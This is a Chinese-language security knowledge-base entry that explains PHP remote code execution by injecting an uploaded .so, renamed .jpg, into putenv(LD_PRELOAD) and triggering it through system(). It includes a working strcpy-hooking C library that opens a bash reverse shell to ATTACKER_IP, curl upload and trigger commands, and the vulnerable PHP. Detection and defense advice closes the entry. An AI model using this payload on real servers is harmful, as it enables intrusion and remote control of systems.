---
id: web-php-rce-source-putenv-ldpreload-upload-jpg-so
title: PHP 源码把可控路径拼进 putenv(LD_PRELOAD) + system 触发：上传 .so 改 jpg 后缀，劫持 strcpy 反弹 Shell
type: scenario
domain: web
path: web/php/rce
technique: php-putenv-controlled-path-ldpreload-upload
tags:
- php
- rce
- ld-preload
- putenv
- upload
- glibc
- strcpy
- reverse-shell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1099
  verified_at: '2026-12-13T01:20:48+08:00'
  notes: 已对照原文 uploadandinject 与图01-04核对：index.php putenv LD_PRELOAD 拼接 image_path、file_exists 前置检查、system 触发、.so 改 jpg 上传、strcpy 钩子与 unsetenv 防递归均一致；未实测
url: /docs/web/php/rce/web-php-rce-source-putenv-ldpreload-upload-jpg-so/
draft: false
kb_aliases:
- putenv LD_PRELOAD 注入
- LD_PRELOAD 上传 jpg
- 劫持 strcpy
- image_path putenv
- PHP 环境变量注入 RCE
- .jpg 后缀加载共享库
---

## 一句话结论

当 PHP 源码把用户可控参数拼进 `putenv("LD_PRELOAD=/web根/$path")`，并在随后调用 `system()` 等会 fork/exec 子进程的函数时，攻击者可先通过上传接口传一个恶意共享库（扩展名白名单只允许图片时改名为 `.jpg` 即可，glibc 不校验后缀），再请求 `?image_path=upload/exp.jpg`，让被 exec 的子进程在启动时加载该库，劫持 `strcpy` 等 libc 函数执行反弹 Shell。

## 原理

- `LD_PRELOAD` 是 glibc 动态链接器读取的环境变量，只在新进程启动时生效，值是共享库路径列表（路径中含 `/` 即可，不要求 `.so` 后缀）；库加载时会先执行其中的 `__attribute__((constructor))` 函数，或直接覆盖同名符号劫持后续调用。
- 源码中 `putenv("LD_PRELOAD=/var/www/html/$img_path")` 把可控的 `$img_path` 拼接进环境变量；`putenv` 修改的是当前 PHP 进程环境，当前进程本身不会重新加载库，但之后 `system("echo Success to load")` 会 fork 并 exec `/bin/sh`，子进程继承环境变量，动态链接器在启动 shell 时加载恶意库。
- 恶意库不依赖 constructor 也可：覆盖 `strcpy` 等被新进程很早调用的 libc 函数，在函数体内先 `unsetenv("LD_PRELOAD")` 再执行 payload——unsetenv 防止 payload 里再次调用 `system()` 时递归加载；`getenv("LD_PRELOAD")==NULL` 时直接返回可避免重复触发。
- 上传扩展名白名单不构成防护：`LD_PRELOAD` 只看文件内容是不是 ELF 共享对象，后缀改成 `.jpg` 仍会被加载；只要上传目录可被 Web 访问/被目标路径引用即可。
- 为什么有效：应用把“文件路径”当成了环境变量值，允许攻击者选择要预加载的本地文件；而同一个请求内又有 `system()` 提供的 exec 触发点，两个条件叠加就形成完整的 RCE 链。

## 触发条件

- PHP 源码中存在 `putenv()` 且参数拼接了用户可控输入（GET/POST/上传文件名等），值指向攻击者可控文件。
- 同一请求（或后续请求）中存在 `system`/`exec`/`mail`/`error_log` 等会创建子进程的调用，且未被 disable_functions 禁用。
- 有可上传文件的入口；扩展名受限时可用图片后缀（`.jpg`）承载 ELF 共享库。
- 目标为 glibc/Linux 环境（musl/Alpine 不读 LD_PRELOAD 同语义），Web 用户对上传目录可读且路径可预测。

## 利用步骤

1. 通过源码泄露（如编辑器备份/交换文件、任意文件读取）拿到 `index.php` 等源码，确认 `putenv("LD_PRELOAD=...$可控...")` 与触发函数 `system(...)`。
2. 编写恶意共享库：覆盖 `strcpy`，入口处 `unsetenv("LD_PRELOAD")` 后执行反弹 Shell 命令；用 `gcc -shared -fPIC exp.c -o exp.so` 编译。
3. 将 `exp.so` 改名为 `exp.jpg` 上传到目标可访问的 upload 目录（绕过只允许 jpg/gif/png 的扩展名校验）。
4. 请求带可控参数的页面，例如 `?image_path=upload/exp.jpg`，让 `putenv` 把 `/var/www/html/upload/exp.jpg` 写入 `LD_PRELOAD`。
5. 同请求触发 `system("echo ...")`，子 shell 启动时加载恶意库并执行 `strcpy` 钩子，反弹 Shell 连回攻击机。
6. 在 Shell 中读取 flag/继续横向；若未连回，检查库路径是否为绝对路径、目标目录可读性与 glibc 版本。

## PoC

```c
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

void payload() {
    system("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'");
}

char *strcpy(char *__restrict __dest, const char *__restrict __src) {
    if (getenv("LD_PRELOAD") == NULL) {
        return 0;
    }
    unsetenv("LD_PRELOAD");   // 防止 payload 内的 system() 递归加载
    payload();
}
```

```bash
gcc -shared -fPIC exp.c -o exp.so
# 上传时将 exp.so 改名为 exp.jpg（扩展名白名单只允许图片）
curl -F "file=@exp.jpg" http://target/upload/upload.php
# 触发：putenv 拼入上传路径，system() 创建子进程时加载
curl "http://target/index.php?image_path=upload/exp.jpg"
```

```php
// 漏洞源码形态（节选）
$PATH = $_GET["image_path"];
putenv("LD_PRELOAD=/var/www/html/$PATH");
system("echo Success to load");
```

## 变体与关联

- 变体：库内改用 `__attribute__((constructor))` 或 hook `getuid`/`popen` 等函数，避免依赖 `strcpy` 调用时机；不同发行版/架构需匹配 libc 版本。
- 变体：无上传入口时，可用日志写入、临时文件、`/proc/self/fd` 等方式落地共享库，见 `[[web-php-rce-putenv-fixed-filename-write-ldpreload-wget]]`（固定文件名写文件）与 `[[web-php-file-inclusion-nginx-body-tempfd-proc-fd-ld-preload-rce]]`（临时文件/proc fd）。
- 关联：`[[web-php-rce-disable-functions-ld-preload]]`（disable_functions 场景下攻击者主动调用 putenv 的绕过，同一 glibc 机制、不同触发面）、`[[web-php-rce-disable-functions-ldpreload-antsword-proxy]]`（工具化上传 .so + 代理）。
- 边界：`putenv` 被禁用、目标为 musl/Alpine、上传目录不可读或路径不可控、同请求无子进程触发点时链不成立；SELinux/容器只读挂载可能阻止加载。

## 检测与防御

- 检测：请求参数值指向上传目录中的图片名且随后页面出现 `Success to load` 类输出；`LD_PRELOAD` 出现在进程环境（`/proc/<pid>/environ`）；上传目录出现 ELF 头（`\x7fELF`）的图片文件。
- 防御：绝不把用户输入拼入 `putenv` 的 `LD_PRELOAD`；对上传文件做真实类型校验（magic bytes）并禁止 Web 目录存放可执行内容；禁用不必要的 `putenv`/`system`；以低权限用户运行 Web，上传目录 `noexec` 并限制读取。
